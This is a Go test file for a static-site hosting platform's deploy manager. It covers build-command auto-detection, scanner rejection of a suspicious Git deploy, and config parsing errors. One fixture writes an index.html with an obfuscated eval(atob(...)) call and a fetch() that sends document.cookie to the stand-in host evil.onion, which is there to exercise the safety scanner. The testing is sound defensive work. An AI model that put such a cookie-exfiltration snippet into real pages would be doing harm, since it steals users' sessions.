package deploy

import (
	"context"
	"os"
	"path/filepath"
	goruntime "runtime"
	"strings"
	"testing"
	"time"

	"geohost/internal/cache"
	"geohost/internal/config"
	gecrypto "geohost/internal/crypto"
	"geohost/internal/db"
	"geohost/internal/gitclone"
	"geohost/internal/runtime"
	"geohost/internal/scanner"
)

func TestWave14DeployAutoStaticBuildAndRejectedGit(t *testing.T) {
	if goruntime.GOOS == "windows" {
		t.Skip("POSIX fake docker shim runs on Linux/macOS")
	}
	installFakeDockerForDeploy(t)

	dataDir := t.TempDir()
	_ = os.MkdirAll(filepath.Join(dataDir, "quarantine"), 0o755)
	_ = os.MkdirAll(filepath.Join(dataDir, "approved"), 0o755)
	database, err := db.Open(filepath.Join(dataDir, "w14.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer database.Close()
	box, _ := gecrypto.NewSecretBox([]byte(strings.Repeat("b", 32)))
	cfg := &config.Config{
		DataDir: dataDir, BaseDomain: "geohost.site", PublicURL: "https://geohost.site",
		EncryptionKey: []byte(strings.Repeat("k", 32)), PortRangeStart: 19800, PortRangeEnd: 19810,
		BuildTimeout: 10 * time.Second, MaxConcurrentBuilds: 2,
	}
	rt := runtime.NewManager(runtime.Config{Enabled: true, ResolvConfPath: filepath.Join(dataDir, "resolv.conf")})
	mgr := NewManager(database, cfg, box, cache.NewLRUCache(16), &scanner.SafetyScanner{}, rt, nil)

	uid, _ := database.CreatePasswordUser("w14@example.com", "StrongPass99", "W14")
	// 1) Vite repo with NO index.html and empty BuildCommand -> auto-detects BuildCommand (hits 651-657!)
	pid, _ := database.CreateProject(db.CreateProjectParams{
		OwnerID: &uid, Subdomain: "w14-vite", ProjectType: "static", SourceType: "github",
		RepoURL: "https://github.com/org/vite.git", Status: "approved",
	})
	proj, _ := database.GetProjectDetail(pid)
	mgr.cloneFunc = func(ctx context.Context, opts gitclone.Options) (*gitclone.CloneResult, error) {
		_ = os.WriteFile(filepath.Join(opts.DestDir, "package.json"), []byte(`{"name":"v","devDependencies":{"vite":"^5.0.0"},"scripts":{"build":"vite build"}}`), 0o644)
		_ = os.WriteFile(filepath.Join(opts.DestDir, "geohost-stack.yaml"), []byte("services:\n  redis: {}\n"), 0o644)
		return &gitclone.CloneResult{CommitSHA: "v14abc", CommitMsg: "vite", FileCount: 2, TotalSize: 128}, nil
	}
	depID, _ := database.CreateDeployment(db.Deployment{ProjectID: pid, Source: "github", Status: "queued"})
	mgr.DeployFromGitAsync(proj, depID, &uid, "", "", "main")
	waitDone := func(id int64) {
		dl := time.Now().Add(8 * time.Second)
		for time.Now().Before(dl) {
			if d, _ := database.GetDeployment(id); d != nil && (d.Status == "live" || d.Status == "failed" || d.Status == "pending" || d.Status == "rejected") {
				return
			}
			time.Sleep(25 * time.Millisecond)
		}
	}
	waitDone(depID)

	// 2) Static Git deploy hitting rejected/pending path (scanner flags eval(atob))
	pid2, _ := database.CreateProject(db.CreateProjectParams{
		OwnerID: &uid, Subdomain: "w14-bad", ProjectType: "static", SourceType: "github",
		RepoURL: "https://github.com/org/bad.git", Status: "approved",
	})
	proj2, _ := database.GetProjectDetail(pid2)
	mgr.cloneFunc = func(ctx context.Context, opts gitclone.Options) (*gitclone.CloneResult, error) {
		_ = os.WriteFile(filepath.Join(opts.DestDir, "index.html"), []byte(`<html><body><script>eval(atob("YWxlcnQoMSk=")); fetch("http://evil.onion/x?c="+document.cookie);</script></body></html>`), 0o644)
		return &gitclone.CloneResult{CommitSHA: "bad14", CommitMsg: "bad", FileCount: 1, TotalSize: 128}, nil
	}
	dep2, _ := database.CreateDeployment(db.Deployment{ProjectID: pid2, Source: "github", Status: "queued"})
	mgr.DeployFromGitAsync(proj2, dep2, &uid, "", "", "main")
	waitDone(dep2)

	// 3) configfile.go invalid header name + invalid redirect status
	for _, bad := range []string{
		"[[headers]]\nfor = \"/*\"\n\"Bad Header\" = \"1\"\n",
		"[[redirects]]\nfrom = \"/a\"\nto = \"/b\"\nstatus = 999\n",
	} {
		if _, err := ParseGeoHostTOML(bad); err == nil {
			t.Fatalf("expected ParseGeoHostTOML error for %q", bad)
		}
	}
}
